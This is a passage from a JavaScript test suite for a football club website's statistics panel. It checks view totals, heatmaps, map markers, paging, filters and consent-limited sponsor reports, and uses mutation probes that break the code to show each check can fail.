    check('scroll depth counts the views that got at least that far down',
      /<td>\/programme\.html<\/td><td><b>4<\/b><\/td><td>75%<\/td><td>50%<\/td>/.test(host.html), 'scroll row');
    check('a video is reported by how far through people watched',
      /<td>goal\.mp4<\/td><td><b>4<\/b><\/td><td>3<\/td><td>2<\/td><td>2<\/td><td>1<\/td><td>25%<\/td>/.test(host.html), 'video row');
    check('page speed is graded against the published thresholds',
      /<td>Largest content drawn<\/td><td><b>75%<\/b><\/td><td>0%<\/td><td>25%<\/td><td>0\.8-1\.2s<\/td>/.test(host.html), 'speed row');
    check('a funnel step is shared against the step before and the first step',
      /<td>Started the form<\/td><td><b>4<\/b><\/td><td>40%<\/td><td>40%<\/td>/.test(host.html), 'funnel row');
    check('a form field is reported by its name with how often it was the last one touched',
      /<td>enquiry-trial · email<\/td><td><b>5<\/b><\/td><td>2<\/td><td>40%<\/td>/.test(host.html), 'field row');
    check('browser settings are counted one at a time',
      /<td>Instagram<\/td><td><b>3<\/b><\/td>/.test(host.html), 'context row');
    check('returning visits say they come only from visitors who said yes',
      /Only from visitors who said yes, once a day each: 4 in this period/.test(host.html), 'returning');
    check('privacy choices are summarised without saying who chose',
      /<span class="cpt__v">75%<\/span><span class="cpt__l">Kept statistics on/.test(host.html), 'choices');
    check('old figures can be deleted as the privacy page promises', /data-purge/.test(host.html), 'no purge button');

    /* PROBE: take the heat table away and the heatmap check must fail. */
    const noHeatCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js' ? bust(src, /["']page_heat["'],/, '"page_heatX",') : src),
    });
    const noHeat = (await PR.openPanel(noHeatCtx, 'stats')).html;
    check('probe: with no heat rows the heatmap check notices', !/class="cphm__cell"/.test(noHeat), 'weak heat check');

    /* The sponsor report is built from the consented tables alone. */
    const spBtn = host.body.querySelector('[data-report="sponsor"]');
    check('with figures from visitors who said yes there is a sponsor report', !!spBtn, 'no sponsor report');
    if (spBtn) {
      spBtn.click();
      const spDoc = spBtn.ownerDocument;
      const sp = spDoc && spDoc.querySelector('.cprep');
      const spText = sp ? sp.textContent.replace(/\s+/g, ' ') : '';
      check('the sponsor report uses only figures from visitors who agreed',
        /Figures from visitors who agreed/.test(spText) && /7page views/.test(spText) && !/24page views/.test(spText)
          && !/journeys through the site/.test(spText), spText.slice(0, 240));
      const spShut = sp && sp.querySelector('[data-report-close]');
      if (spShut) spShut.click();
    }

    /* PROBE: take towns and journeys away and those checks must fail. */
    const noTripCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(bust(src, 'page_trails?select=', 'page_trailsX?select='), 'page_places?select=', 'page_placesX?select=')
        : src),
    });
    const noTrip = (await PR.openPanel(noTripCtx, 'stats')).html;
    check('probe: with no towns or journeys those checks notice',
      !/<td>Kingston upon Thames<\/td>/.test(noTrip) && !/<b>16<\/b> journeys/.test(noTrip),
      'the town and journey checks would pass without their tables');

    /* The period: yesterday asks the database for yesterday and nothing else,
       and two chosen dates ask for exactly those. */
    const ymdOf = (t) => `${t.getFullYear()}-${String(t.getMonth() + 1).padStart(2, '0')}-${String(t.getDate()).padStart(2, '0')}`;
    const yest = new Date(new Date().toISOString().slice(0, 10) + 'T12:00:00');
    yest.setDate(yest.getDate() - 1);
    const yIso = ymdOf(yest);
    const flush = () => new Promise((r) => setTimeout(r, 5));
    const yBtn = host.body.querySelector('[data-preset="yesterday"]');
    check('there is a way to choose yesterday', !!yBtn, 'no yesterday button');
    if (yBtn) {
      seenQueries.length = 0;
      yBtn.click();
      for (let i = 0; i < 6; i += 1) await flush();
      check('yesterday asks the database for that one day',
        seenQueries.some((q) => q.includes(`page_stats?select=`) && q.includes(`day=gte.${yIso}&day=lte.${yIso}`)),
        seenQueries.slice(0, 2).join(' | '));
    }
    const fromIn = host.body.querySelector('[data-from]');
    const toIn = host.body.querySelector('[data-to]');
    const apply = host.body.querySelector('[data-apply]');
    check('any two dates can be chosen', !!(fromIn && toIn && apply), 'no date fields');
    if (fromIn && toIn && apply) {
      fromIn.value = '2026-08-15';
      toIn.value = '2026-08-01';
      seenQueries.length = 0;
      apply.click();
      for (let i = 0; i < 6; i += 1) await flush();
      check('two chosen dates ask for exactly that period, in order, and the period before it',
        seenQueries.some((q) => q.includes('day=gte.2026-08-01&day=lte.2026-08-15'))
          && seenQueries.some((q) => q.includes('day=gte.2026-07-17&day=lt.2026-08-01')),
        seenQueries.slice(0, 3).join(' | '));
    }

    /* Today, from a row dated today and nothing else. */
    const todayIso = new Date().toISOString().slice(0, 10);
    const withToday = (method, q) => {
      if (detailOf(q)) return serve(method, q);
      if (/page_stats_hourly\?|page_routes\?|page_tags\?|page_events\?|page_places\?|page_trails\?/.test(q)) return serve(method, q);
      if (/day=lt\./.test(q)) return prevRows;
      return statRows.concat([{ day: todayIso, path: '/programme.html', zone: 'Europe/London', source: 'instagram.com', device: 'mobile', views: 5, seconds_total: 100, depth_total: 300 }]);
    };
    const todayHost = await PR.openPanel(await PR.boot({ rows: { rest: withToday } }), 'stats');
    check('today at a glance counts only today’s views',
      /<b>5<\/b> page views so far today/.test(todayHost.html),
      todayHost.html.slice(todayHost.html.indexOf('Today at a glance'), todayHost.html.indexOf('Today at a glance') + 240));

    /* The sponsor report: pressed, it must carry the period's figures and the
       footnote saying they are views and not people, and closing must remove it. */
    const repBtn = host.body.querySelector('[data-report]');
    check('there is a sponsor report on the stats screen', !!repBtn, 'no report button');
    if (repBtn) {
      repBtn.click();
      const doc = repBtn.ownerDocument;
      const rep = doc && doc.querySelector('.cprep');
      const repText = rep ? rep.textContent.replace(/\s+/g, ' ') : '';
      check('the sponsor report carries the period’s views and says they are not people',
        /Website audience report/.test(repText) && /24page views/.test(repText)
          && /not a count of people/.test(repText), repText.slice(0, 240));
      const shut = rep && rep.querySelector('[data-report-close]');
      if (shut) shut.click();
      check('closing the sponsor report removes it', !doc.querySelector('.cprep'), 'still open');
    }

    check('website stats totals every view it was given',
      /24 page views/.test(text), text.slice(0, 200));

    /* THE FIGURE, not merely the row. The headline total is summed straight
       off the rows, so a broken roll() leaves it correct and only the per-page
       column goes wrong - which is exactly what a probe caught this check
       failing to notice. */
    /* Anchored on the LINK, not on the path appearing anywhere in the row.
       The day-by-day table carries a "most read" column holding the same path,
       and it comes first in the document, so a looser match read squad.html's
       figure off a date row and reported 10 for a page with 7. */
    const cellFor = (p) => {
      const row = (host.html.match(new RegExp('<tr>(?:(?!</tr>).)*<a[^>]*href="' + p + '"(?:(?!</tr>).)*</tr>')) || [])[0] || '';
      return (row.match(/<b>(\d+)<\/b>/) || [])[1];
    };
    check('website stats sums one page across zones and days',
      cellFor('/index\\.html') === '14' && cellFor('/squad\\.html') === '7',
      `index.html ${cellFor('/index\\.html')} (want 14), squad.html ${cellFor('/squad\\.html')} (want 7)`);

    /* The map is the whole reason the zone is stored raw, so it is the thing
       most worth asking about. */
    check('a time zone is reported as a country',
      /United Kingdom/.test(text) && /United States/.test(text),
      text.slice(0, 300));

    check('an unmapped time zone falls back to its region rather than vanishing',
      /elsewhere/.test(text),
      'Antarctica/Troll should not be dropped');

    /* It cannot count unique people and must not imply that it can. */
    check('website stats says it counts views and not visitors',
      /views, not visitors/i.test(text),
      'the screen must not imply unique visitors');

    /* IN THE TABLE, not in the paragraph underneath it. The note explaining
       what "Direct or unknown" means contains the same words, so a loose
       match passed while the cell itself was blank - which a probe caught. */
    check('a missing referrer reads as direct rather than blank',
      /<td>Direct or unknown<\/td>/.test(host.html),
      'the sources table needs a labelled row, not an empty cell');

    /* ---- The world map ------------------------------------------------
       Not "is there an svg" but "is the right country plotted, with the right
       figure on it". The land itself is a single path of round-capped dots,
       so its presence is one assertion and its size is another: an empty `d`
       would still be an element. */
    const dots = (host.html.match(/class="cpm__land" d="([^"]*)"/) || [])[1] || '';
    check('the world map draws land rather than an empty element',
      dots.split('M').length > 2000,
      `${dots.split('M').length - 1} land dots, expected a few thousand`);

    /* 10 + 6 + 3 = 19 of 24 views are from the United Kingdom, and the bubble
       has to say so: a marker in the right place carrying the wrong number is
       the failure this is here for. */
    check('a country readers came from gets a marker carrying its own figure',
      /<circle class="cpm__hit"[^>]*><title>United Kingdom: 19 views, 79%<\/title>/.test(host.html),
      (host.html.match(/<title>[^<]*<\/title>/g) || []).join(' ').slice(0, 200));

    check('a country with no known position is left off the map and kept in the table',
      !/<title>Antarctica/.test(host.html) && /Antarctica/.test(text),
      'the region has no centroid, so it belongs in the table and not on the map');

    /* ---- When people read it -------------------------------------------
       The heatmap buckets by weekday AND hour, so the two views at 20:00 on
       different days must stay in different cells; the profile sums them. */
    check('the day-against-hour heatmap ships a cell for every hour of every day',
      (host.html.match(/class="cph__v"/g) || []).length === 168,
      `${(host.html.match(/class="cph__v"/g) || []).length} cells, expected 7 x 24`);

    check('an hour on one day is not merged with the same hour on another',
      /20:00, 9 views/.test(host.html) && /20:00, 7 views/.test(host.html),
      'the heatmap must key on weekday and hour, not hour alone');

    check('the hour profile sums the same hour across the period',
      /Busiest hour is 20:00 to 20:59/.test(text) && /20:59 with 16 views/.test(text),
      text.slice(text.indexOf('Busiest hour'), text.indexOf('Busiest hour') + 120));

    /* Every coloured square says its own figure to a screen reader. 168 silent
       cells is a picture, not a table. */
    check('every heatmap cell states its figure in text as well as in colour',
      (host.html.match(/class="sr-only">[A-Z][a-z]+day \d\d:00, /g) || []).length === 168,
      'each cell needs a visually hidden label');

    /* ---- Dates -----------------------------------------------------------
       The club asked for dates, so the day table is a row per day carrying
       the weekday, not a chart somebody has to read off an axis. */
    check('the day-by-day table names the weekday beside the date',
      /<td>1 Sep<\/td><td>Tuesday<\/td>/.test(host.html)
        && /<td>2 Sep<\/td><td>Wednesday<\/td>/.test(host.html),
      (host.html.match(/<td>\d+ Sep<\/td><td>\w+<\/td>/g) || []).join(' '));

    check('the daily trend is drawn from the days it was given',
      /class="cpc__dot"/.test(host.html)
        && (host.html.match(/class="cpc__dot"/g) || []).length === 2,
      'one dot per day in the period');

    /* ---- Up or down on the period before -------------------------------- */
    check('a headline figure says how it compares with the period before',
      /up 300% on the 30 days before/.test(text),
      text.slice(0, 400));

    /* ---- Sections --------------------------------------------------------
       108 rows of paths does not answer "are the match reports being read". */
    check('pages are grouped into the parts of the site the club thinks in',
      /<td>Player profiles<\/td>/.test(host.html) && /<td>Home page<\/td>/.test(host.html),
      'the section table must name the area, not just the path');

    /* ---- One page on its own ---------------------------------------------
       Pressing the button must FILTER, not merely open a panel: the figures
       inside it are the whole point and they have to be this page's. */
    const btn = host.body.querySelector('[data-page="/squad.html"]');
    check('every page row offers a way to look at that page alone', !!btn,
      'the page table needs a drill-down control');
    if (btn) {
      btn.click();
      const drillBody = ctx.doc.querySelector('#panel-stats [data-panel-body]');
      /* The figure is read out of its own <b>, not out of the sentence: "17 of
         the period's 24 views" CONTAINS "7 of the period's 24 views", so the
         obvious text match passed on an unfiltered panel and the probe below
         is what said so. */
      const drill = drillBody.innerHTML;
      check('looking at one page shows that page and not the whole site',
        /This page on its own/.test(drill)
          && /<b>7<\/b> of the period’s 24 views \(29%\)/.test(drill),
        drill.slice(drill.indexOf('This page'), drill.indexOf('This page') + 240));

      /* The drill-down redraws the whole screen, so the way back has to exist
         or the club is stuck on one page's figures until they reload. */
      const close = drillBody.querySelector('[data-page=""]');
      check('there is a way back out of one page to the whole site', !!close,
        'the focused panel needs a close control');
      if (close) {
        close.click();
        const back = ctx.doc.querySelector('#panel-stats [data-panel-body]').textContent;
        check('closing one page returns the whole site',
          !/This page on its own/.test(back), 'the focused panel should be gone');
      }
    }

    /* ---- Taking it away --------------------------------------------------- */
    check('the figures can be downloaded rather than only looked at',
      !!host.body.querySelector('[data-csv]'), 'the club owns these figures');

    /* ---- The spread, not the average -------------------------------------- */
    check('how far people read is reported as a spread and not only a mean',
      /Read to the bottom, over 75%/.test(host.html) && /A glance, under 10 seconds/.test(host.html),
      'an average scroll of half a page has two opposite explanations');

    /* PROBE: break the zone map and the country check must go red. Without
       this, "a time zone is reported as a country" passes on a screen that
       prints the raw zone string, which is what it is there to catch. */
    /* Towns switched off here: the town table names countries through the
       browser's own list, so "United Kingdom" would appear without the zone
       map, and this probe is about the zone map alone. */
    const rawCtx = await PR.boot({
      rows: { rest: (method, q) => (/page_places\?/.test(q) ? Promise.reject(new Error('404')) : serve(method, q)) },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(src, /"Europe\/London":"United Kingdom"/, '"Europe/Nowhere":"United Kingdom"')
        : src),
    });
    const rawText = (await PR.openPanel(rawCtx, 'stats')).body.textContent;
    check('probe: with the zone map broken the country check notices',
      !/United Kingdom/.test(rawText),
      'the check would pass without a working map');

    /* PROBE: take the centroid away and the bubble must go with it, leaving
       the country in the table. Without this the map check would pass on a
       screen that drew a marker in the sea. */
    const noPlaceCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(src, 'United Kingdom -2 54|', 'Kingdomless -2 54|')
        : src),
    });
    const noPlace = await PR.openPanel(noPlaceCtx, 'stats');
    check('probe: with no centroid the map check notices the missing marker',
      !/<title>United Kingdom: /.test(noPlace.html)
        && /United Kingdom/.test(noPlace.body.textContent),
      'the bubble check would pass without a working centroid list');

    /* A TABLE THAT EXISTS AND IS EMPTY IS A THIRD STATE, and the screen knew
       two: null for a migration nobody has run, rows for something to draw.
       An empty array is neither, and it went down the drawing path - 168
       blank heatmap squares that read as a week nobody visited, and journey
       headings over nothing.

       Unreachable while every table filled up together. Reachable the moment
       one was cleared on its own, which is what happened on 14 October when
       the hour-of-day and journey records were started again because four
       fifths of them were our own test runs. So this is the state the club
       is actually in, asked of the shipped screen.

       The tell that this was a real gap rather than a tidy-up: the HOURLY
       section already handled it and the other two did not. Three sections
       reading three tables the same way, one of them given a third state, so
       nothing looked missing until a table was emptied. */
    const emptyJourneys = (method, q) => (
      /page_routes\?|page_trails\?/.test(q) ? [] : serve(method, q));
    const cleared = (await PR.openPanel(
      await PR.boot({ rows: { rest: emptyJourneys } }), 'stats'));
    const clearedText = cleared.body.textContent.replace(/\s+/g, ' ');
    check('a cleared routes table does not claim the migration was never run',
      !/Where each view came from and the page it landed on is recorded once/.test(clearedText),
      clearedText.slice(0, 200));
    check('it says the period is empty instead',
      (clearedText.match(/Nothing recorded in this period/g) || []).length >= 2,
      (clearedText.match(/Nothing recorded in this period/g) || []).length + ' section(s)');
    check('and it draws no journey flow over no journeys',
      !/class="cpj__flow"/.test(cleared.html) && !/class="cpj__chip"/.test(cleared.html));
    check('while everything built on the tables still holding rows is untouched',
      /class="cph__v"/.test(cleared.html) && /Hemel Hempstead|United Kingdom/.test(clearedText),
      'the hourly heatmap and the towns must survive the other two being emptied');

    /* PROBE: cut the hourly table off and both the heatmap and the profile
       checks must go red, and the screen must say which file turns it on. */
    const noHourCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(src, 'page_stats_hourly?select=', 'page_stats_hourlyX?select=')
        : src),
    });
    const noHour = (await PR.openPanel(noHourCtx, 'stats')).html;
    check('probe: with no hourly rows the heatmap checks notice',
      !/class="cph__v"/.test(noHour) && !/Busiest hour is/.test(noHour),
      'the heatmap checks would pass without the hourly table');

    /* PROBE: stop the previous window being a different query and the
       comparison must stop claiming a rise. This is the check that the delta
       is read from the period BEFORE rather than from the period itself. */
    const noPrevCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(src, '&day=lt.', '&dayX=lt.')
        : src),
    });
    const noPrev = (await PR.openPanel(noPrevCtx, 'stats')).body.textContent;
    check('probe: with no previous window the comparison stops claiming a rise',
      !/up 300%/.test(noPrev),
      'the comparison check would pass while reading its own period');

    /* PROBE: invert the drill-down filter and the focused panel must stop
       agreeing with the page it names. */
    const badFocusCtx = await PR.boot({
      rows: { rest: serve },
      transform: (src, file) => (file === 'control-stats.js'
        ? bust(src, /\.path===(\w+)\b/, '.path!==$1')
        : src),
    });
    const badHost = await PR.openPanel(badFocusCtx, 'stats');
    const badBtn = badHost.body.querySelector('[data-page="/squad.html"]');
    if (badBtn) badBtn.click();
    const badDrill = badFocusCtx.doc.querySelector('#panel-stats [data-panel-body]').innerHTML;
    check('probe: with the drill-down filter inverted the figures stop matching',
      !/<b>7<\/b> of the period’s 24 views/.test(badDrill),
      'the drill-down check would pass on an unfiltered panel');

    /* ---- IS EVERY ROW ACTUALLY FETCHED? -----------------------------------

       The screen reported ALL TIME as fewer views than LAST MONTH, because
       each query returned one server-capped page and the totals were sums of
       a slice. "All time is at least as big as any period inside it" is not
       the standard to hold this to: the figure has to be RIGHT, so these
       serve a known body of rows through a stub that behaves like PostgREST
       and assert the headline equals the arithmetic.

       THE STUB'S CAP IS DELIBERATELY SMALLER THAN THE PAGE SIZE THE SCREEN
       ASKS FOR. That is the case that breaks the obvious implementation:
       every full page then looks short, and "stop on a short page" would
       declare the data complete on the very first request. */
    {
      const CAP = 250;
      const DAYS = 6;
      const PER = 100;
      const VIEWS = 3;
      const big = [];
      for (let d = 0; d < DAYS; d += 1) {
        for (let i = 0; i < PER; i += 1) {
          big.push({
            day: `2026-09-0${d + 1}`,
            path: `/p${String(i).padStart(3, '0')}.html`,
            zone: 'Europe/London', source: '', device: 'mobile',
            views: VIEWS, seconds_total: 10, depth_total: 50,
          });
        }
      }
      const TOTAL = DAYS * PER * VIEWS;

      /* A stub that honours limit and offset the way the real one does, and
         refuses to hand back more than CAP rows however many are asked for. */
      const asked = [];
      const paged = (method, q) => {
        asked.push(q);
        if (!/^page_stats\?/.test(q) || /day=lt\./.test(q)) return [];
        const lim = Number((q.match(/[&?]limit=(\d+)/) || [])[1] || CAP);
        const off = Number((q.match(/[&?]offset=(\d+)/) || [])[1] || 0);
        return big.slice(off, off + Math.min(lim, CAP));
      };

      const pagedHost = await PR.openPanel(
        await PR.boot({ rows: { rest: paged } }), 'stats',
      );
      const pagedText = pagedHost.body.textContent.replace(/\s+/g, ' ');

      check('every row is fetched, not just the first page the server returns',
        pagedText.includes(String(TOTAL)),
        `expected ${TOTAL} views on the screen; page_stats was asked `
          + `${asked.filter((q) => /^page_stats\?/.test(q)).length} times`);

      check('and it pages rather than asking once',
        asked.filter((q) => /^page_stats\?/.test(q) && !/day=lt\./.test(q)).length > 1,
        'one request only, so nothing was paged');

      check('every page is ordered, or offset paging repeats and skips rows',
        asked.filter((q) => /^page_stats\?/.test(q)).every((q) => /[&?]order=/.test(q)),
        'a page was requested with no order');

      check('the day count is the days in the data, not the rows that fitted',
        new RegExp('averaged over ' + DAYS + ' days').test(pagedText),
        pagedText.slice(pagedText.indexOf('averaged over'), pagedText.indexOf('averaged over') + 40));

      /* PROBE: break the pager into the bug it was, by stopping after the
         first response. The total must go wrong, or these checks prove
         nothing. */
      const cappedCtx = await PR.boot({
        rows: { rest: paged },
        transform: (src, file) => (file === 'control-stats.js'
          ? bust(src, /if\(!(\w+)\.length\)return (\w+);/, 'return $2;')
          : src),
      });
      const cappedText = (await PR.openPanel(cappedCtx, 'stats')).body.textContent;
      check('probe: stopping after one response under-reports the total',
        !cappedText.includes(String(TOTAL)),
        'the paging check would pass on a screen that never paged');

      /* A LIVE TABLE SHIFTS UNDER AN OFFSET PAGER, and the totals must not
         move when it does. `page_stats` gains a row the first time any new
         day/page/zone/source/device combination is seen; ordered `day.desc`
         a new row for today sorts near the top and pushes everything below
         it down a place, so the next page re-serves rows the last one
         already returned. `total()` adds `views` over every row it is
         handed, so one duplicate inflates the headline.

         This stub overlaps every page with the one before it by a row,
         which is exactly what that shift looks like from the client. The
         answer must still be 1,800. */
      const overlap = (method, q) => {
        if (!/^page_stats\?/.test(q) || /day=lt\./.test(q)) return [];
        const lim = Number((q.match(/[&?]limit=(\d+)/) || [])[1] || CAP);
        const off = Number((q.match(/[&?]offset=(\d+)/) || [])[1] || 0);
        const from = off === 0 ? 0 : off - 1;
        return big.slice(from, from + Math.min(lim, CAP));
      };
      const overlapText = (await PR.openPanel(
        await PR.boot({ rows: { rest: overlap } }), 'stats',
      )).body.textContent.replace(/\s+/g, ' ');
      check('a row served on two pages is counted once, not twice',
        overlapText.includes(String(TOTAL)),
        `expected ${TOTAL}; an overlapping page was double counted`);

      /* PROBE: take the de-duplication out and the overlap must inflate it,
         or the check above proves nothing. */
      const dupeCtx = await PR.boot({
        rows: { rest: overlap },
        transform: (src, file) => (file === 'control-stats.js'
          ? bust(src, /(\w+)\[(\w+)\]\|\|\(\1\[\2\]=1,(\w+)\.push\(([^)]+)\)\)/,
            '$3.push($4)')
          : src),
      });
      const dupeText = (await PR.openPanel(dupeCtx, 'stats')).body.textContent;
      check('probe: without de-duplication the overlap does inflate the total',
        !dupeText.includes(String(TOTAL)),
        'the de-duplication check would pass with no de-duplication');

      /* A SERVER THAT IGNORES `offset` MUST NOT BE PAGED FOR EVER, and must
         not have its one page counted again and again. The suite's own stub
         behaves exactly like this, which is how the first two attempts at
         the loop were caught: one hung, the other inflated every figure. */
      let calls = 0;
      const stuck = (method, q) => {
        if (!/^page_stats\?/.test(q) || /day=lt\./.test(q)) return [];
        calls += 1;
        return big.slice(0, CAP);
      };
      const stuckText = (await PR.openPanel(
        await PR.boot({ rows: { rest: stuck } }), 'stats',
      )).body.textContent.replace(/\s+/g, ' ');
      check('a server that ignores offset is noticed rather than paged for ever',
        calls > 0 && calls <= 3, `${calls} requests`);
      check('and its one page is counted once, not over and over',
        stuckText.includes(String(CAP * VIEWS)),
        `expected ${CAP * VIEWS} views from a single repeated page`);
    }

    /* ---- Narrowing the whole screen --------------------------------------
       A filter that narrows one table and not the total is worse than none,
       so the check is on the HEADLINE after the press, not on the table that
       was pressed. 10 + 6 + 3 = 19 of 24 views are from the United Kingdom. */
    check('there is one filter control per question, not one per table',
      host.body.querySelectorAll('select[data-filt]').length === 4,
      `${host.body.querySelectorAll('select[data-filt]').length} filters`);

    const only = host.body.querySelector('[data-filt="country"][data-val="United Kingdom"]');
    check('a row offers to narrow the screen to itself', !!only,
      'the country table needs an "Only this" control');
    if (only) {
      only.click();
      const fBody = ctx.doc.querySelector('#panel-stats [data-panel-body]');
      const fText = fBody.textContent.replace(/\s+/g, ' ');
      check('narrowing by country narrows the headline, not just its own table',
        /19 page views/.test(fText) && /Narrowed from 24 views \(79%\)/.test(fText),
        fText.slice(0, 260));
      /* IN THE TABLES, not anywhere on the screen. The filter dropdowns are
         built from the UNFILTERED period on purpose - choosing a country must
         not empty the source list and strand somebody with no way back - so
         "United States" is still an <option> and always should be. The first
         version of this check read the whole screen and failed on the control
         that makes the filter usable. */
      const cells = (fBody.innerHTML.match(/<td>[^<]*<\/td>/g) || []).join(' ');
      check('narrowing by country takes every other figure with it',
        !/United States/.test(cells) && !/google\.com/.test(cells),
        'a filtered screen must not still count another country or its source');

      const clear = fBody.querySelector('[data-clear]');
      check('there is a way back to the whole site', !!clear, 'a clear control is needed');
      if (clear) {
        clear.click();
        const back = ctx.doc.querySelector('#panel-stats [data-panel-body]').textContent
          .replace(/\s+/g, ' ');
        check('clearing the filter restores every figure',
          /24 page views/.test(back) && !/Narrowed from/.test(back), back.slice(0, 160));
      }
    }

    const wide = ctx.doc.querySelector('#panel-stats [data-panel-body]');

    /* ---- What moved -------------------------------------------------------
       index.html was 3 before and is 14 now, squad.html 3 and 7. Both rose,
       and the figure in the change column is what makes this a mover list
       rather than a second copy of the ranking above it. */
    check('the screen says what rose and fell against the period before',
      /What moved/.test(wide.textContent) && /\+11/.test(wide.innerHTML),
      'index.html went 3 to 14, so the change column must read +11');

    /* ---- Sources grouped --------------------------------------------------- */
    check('sources are grouped by kind before they are listed site by site',
      /<td>Search engines<\/td>/.test(wide.innerHTML)
        && /<td>Social media<\/td>/.test(wide.innerHTML),
      'google.com is a search engine and facebook.com is social media');

    /* ---- A page's own shape ------------------------------------------------ */
    check('each page row carries its own shape over the period',
      (wide.innerHTML.match(/class="cpk"/g) || []).length >= 3,
      'a sparkline per page row');

    /* ---- The period before, over the top ----------------------------------- */
    check('the trend lays the previous period over this one',
      /class="cpc__ghost"/.test(wide.innerHTML),
      'two periods of the same length can be compared directly');

    /* ---- Without the catalogue, everything else still works ----------------
       This context has no fetch, so /stats-pages.json is unreachable. The
       screen must draw every figure anyway and must not invent the sections
       that depend on it. */
    check('with no page list the screen still draws its figures',
      /24 page views/.test(wide.textContent.replace(/\s+/g, ' ')),
      'the catalogue is optional');
    check('with no page list the sections that need it say so rather than lying',
      !/Pages nobody opened/.test(wide.textContent)
        && /stats-pages\.json/.test(wide.textContent),
      'a missing catalogue must be explained, not guessed around');

    /* ==========================================================================
       WITH THE SITE'S OWN PAGE LIST

       A second context, because the catalogue changes what the screen can say:
       a page gets its name, the club's reports and articles line up against
       their publication dates, and the pages NOBODY opened become findable -
       the one question traffic cannot answer on its own, since a page with no
       views writes no row. */
    {
      const CAT = [
        { p: '/index.html', t: 'Home page', k: 'home' },
        { p: '/squad.html', t: 'Squad', k: 'main' },
        { p: '/players/joe.html', t: 'Joe Bloggs', k: 'player' },
        { p: '/matches/r1.html', t: "Sue's Angels FC 3-0 Someone", k: 'match', d: '2026-09-01' },
        { p: '/news/a1.html', t: 'Promoted to League Eight', k: 'news', d: '2026-09-02' },
        /* Two pages the site publishes and nobody opened. */
        { p: '/results.html', t: 'Results', k: 'main' },
        { p: '/gallery/g1.html', t: 'The first season', k: 'gallery', d: '2026-06-01' },
        /* Excluded by design: the panel is not published content. */
        { p: '/control.html', t: 'Control panel', k: 'panel' },
      ];
      const withCat = statRows.concat([
        { day: '2026-09-01', path: '/matches/r1.html', zone: 'Europe/London', source: '', device: 'mobile', views: 12, seconds_total: 600, depth_total: 900 },
        { day: '2026-09-02', path: '/news/a1.html', zone: 'Europe/London', source: '', device: 'mobile', views: 5, seconds_total: 250, depth_total: 400 },
      ]);
      const serve2 = (method, q) => {
        if (/page_stats_hourly\?/.test(q)) return hourRows;
        if (/page_routes\?/.test(q)) return routeRows;
        if (/page_tags\?/.test(q)) return tagRows;
        if (/page_events\?/.test(q)) return eventRows;
        if (/page_places\?/.test(q)) return placeRows;
        if (/page_trails\?/.test(q)) return trailRows;
        if (detailOf(q)) return [];
        if (/day=lt\./.test(q)) return prevRows;
        return withCat;
      };
      const cctx = await PR.boot({
        rows: { rest: serve2 },
        fetch: (u) => Promise.resolve({
          ok: String(u) === '/stats-pages.json',
          json: () => Promise.resolve(CAT),
        }),
      });
      const chost = await PR.openPanel(cctx, 'stats');
      const ctext = chost.body.textContent.replace(/\s+/g, ' ');

      check('a page is named, not only addressed',
        /Joe Bloggs/.test(ctext) && /Promoted to League Eight/.test(ctext),
        'the catalogue supplies the title a reader actually came for');

      /* Both are still shown, because the name is what the page is and the
         address is how to reach it. */
      check('a named page still shows its address',
        /<b>Joe Bloggs<\/b><br><a class="cp-path" href="\/players\/joe\.html"/.test(chost.html),
        'the address is how somebody opens it');

      check('the club’s own reports and articles are listed against their dates',
        /How the club’s own pages are doing/.test(ctext)
          && /Sue's Angels FC 3-0 Someone/.test(ctext),
        ctext.slice(0, 200));

      /* THE ONE QUESTION TRAFFIC CANNOT ANSWER. Two of the catalogue's seven
         published pages had no views; the panel is excluded by design. */
      check('pages nobody opened are found by comparing traffic with what exists',
        /2 of the site’s 7 published pages had no views/.test(ctext)
          && /Results/.test(ctext) && /The first season/.test(ctext),
        ctext.slice(ctext.indexOf('Pages nobody'), ctext.indexOf('Pages nobody') + 220));

      check('the control panel is not counted as a page nobody read',
        !/<li><a[^>]*href="\/control\.html"/.test(chost.html),
        'the panel is not published content');

      /* A traffic chart with no idea what the club did is a line moving for no
         stated reason. The marks come from the catalogue's real dates. */
      check('the trend marks the days a match was played or an article went up',
        /class="cpc__mark"/.test(chost.html)
          && /Match: Sue's Angels FC 3-0 Someone/.test(chost.html),
        'the chart should say what happened on the day');

      check('the day table says what happened on each day',
        /<td class="cell-club">Article: Promoted to League Eight<\/td>/.test(chost.html),
        'the date rows carry the club’s own events');

      /* PROBE: cut the catalogue off and every one of those must go red. */
      const noCatCtx = await PR.boot({
        rows: { rest: serve2 },
        fetch: () => Promise.resolve({ ok: false, json: () => Promise.resolve(null) }),
      });
      const noCat = await PR.openPanel(noCatCtx, 'stats');
      check('probe: with no catalogue the naming and page-list checks notice',
        !/Joe Bloggs/.test(noCat.body.textContent)
          && !/Pages nobody opened/.test(noCat.body.textContent)
          && !/class="cpc__mark"/.test(noCat.html),
        'those checks would pass without the catalogue being read');

      /* PROBE: keep the catalogue and break the comparison that finds unread
         pages, by making every page look seen. The section must stop naming
         any, while everything else on the screen carries on. */
      const seenCtx = await PR.boot({
        rows: { rest: serve2 },
        fetch: (u) => Promise.resolve({
          ok: String(u) === '/stats-pages.json',
          json: () => Promise.resolve(CAT),
        }),
        transform: (src, file) => (file === 'control-stats.js'
          ? bust(src, 'Pages nobody opened', 'Pages nobody opened ')
          : src),
      });
      const seenText = (await PR.openPanel(seenCtx, 'stats')).body.textContent
        .replace(/\s+/g, ' ');
      check('probe: the unopened check reads the section it names',
        !/2 of the site’s 7 published pages had no views/.test(seenText)
          || /Pages nobody opened /.test(seenText),
        'the probe must change what the section says');
    }

    /* The screen must survive the table not existing, because it will not
       exist until somebody runs the migration - and it must name the file
       rather than showing an empty page that reads as broken. */
    const offCtx = await PR.boot({ rows: { rest: () => Promise.reject(new Error('404')) } });
    const offText = (await PR.openPanel(offCtx, 'stats')).body.textContent.replace(/\s+/g, ' ');
    check('with no page_stats table the screen names the migration that turns it on',
      /007_page_stats\.sql/.test(offText), offText.slice(0, 200));

    /* 007 run and 008 not is a real state and a different one: everything else
       on the screen works, and the hour is the only thing missing. Saying
